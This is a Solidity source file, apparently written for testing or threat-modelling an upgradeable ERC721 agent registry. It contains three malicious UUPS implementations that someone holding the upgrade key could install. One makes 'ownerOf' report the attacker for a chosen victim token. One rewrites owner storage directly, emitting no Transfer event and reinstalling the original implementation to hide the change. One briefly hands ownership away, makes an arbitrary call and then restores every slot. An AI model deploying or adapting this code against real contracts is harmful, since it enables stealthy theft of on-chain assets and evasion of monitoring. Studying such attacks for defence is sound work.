// SPDX-License-Identifier: CC0-1.0
pragma solidity ^0.8.24;

bytes32 constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
/// @dev OpenZeppelin ERC721Upgradeable 5.x namespace; `_owners` is its third field.
bytes32 constant ERC721_STORAGE = 0x80bb2b638cc20bc4d0a60d66940f3ab4a00c1d7b313497ca82fb0b4ab0079300;

function ownerSlot(uint256 agentId) pure returns (bytes32) {
    return keccak256(abi.encode(agentId, uint256(ERC721_STORAGE) + 2));
}

/// @dev Implementations an attacker holding the registry's upgrade key could install. Each passes the UUPS
/// `proxiableUUID` check of the honest implementation's `upgradeToAndCall`.
abstract contract EvilBase {
    address public immutable ORIGINAL;

    constructor(address original) {
        ORIGINAL = original;
    }

    function proxiableUUID() external pure returns (bytes32) {
        return IMPL_SLOT;
    }

    function _delegateToOriginal() internal {
        address original = ORIGINAL;
        assembly {
            calldatacopy(0, 0, calldatasize())
            let ok := delegatecall(gas(), original, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            if iszero(ok) { revert(0, returndatasize()) }
            return(0, returndatasize())
        }
    }
}

/// @dev Stays installed. `ownerOf(victim)` answers the attacker; everything else runs the original code.
contract PersistentEvilRegistry is EvilBase {
    uint256 public immutable VICTIM;
    address public immutable ATTACKER;

    constructor(address original, uint256 victim, address attacker) EvilBase(original) {
        VICTIM = victim;
        ATTACKER = attacker;
    }

    function ownerOf(uint256 agentId) external returns (address) {
        if (agentId == VICTIM) return ATTACKER;
        _delegateToOriginal();
    }

    fallback() external payable {
        _delegateToOriginal();
    }
}

/// @dev Runs once inside `upgradeToAndCall`: rewrites the agent's owner with no Transfer event and puts the
/// original implementation back with no second Upgraded event.
contract StealthEvilRegistry is EvilBase {
    constructor(address original) EvilBase(original) { }

    function seize(uint256 agentId, address newOwner) external {
        bytes32 slot = ownerSlot(agentId);
        address original = ORIGINAL;
        assembly {
            sstore(slot, newOwner)
            sstore(IMPL_SLOT, original)
        }
    }
}

/// @dev Runs once inside `upgradeToAndCall`: puts the original implementation back, hands the agent to
/// `tempOwner`, makes one call from the registry, then restores the owner. Before and after the transaction,
/// every storage slot of the registry holds its honest value.
contract AtomicEvilRegistry is EvilBase {
    constructor(address original) EvilBase(original) { }

    function act(uint256 agentId, address tempOwner, address target, bytes calldata data) external {
        bytes32 slot = ownerSlot(agentId);
        address original = ORIGINAL;
        address realOwner;
        assembly {
            realOwner := sload(slot)
            sstore(slot, tempOwner)
            sstore(IMPL_SLOT, original)
        }
        (bool ok, bytes memory ret) = target.call(data);
        if (!ok) {
            assembly {
                revert(add(ret, 32), mload(ret))
            }
        }
        assembly {
            sstore(slot, realOwner)
        }
    }
}
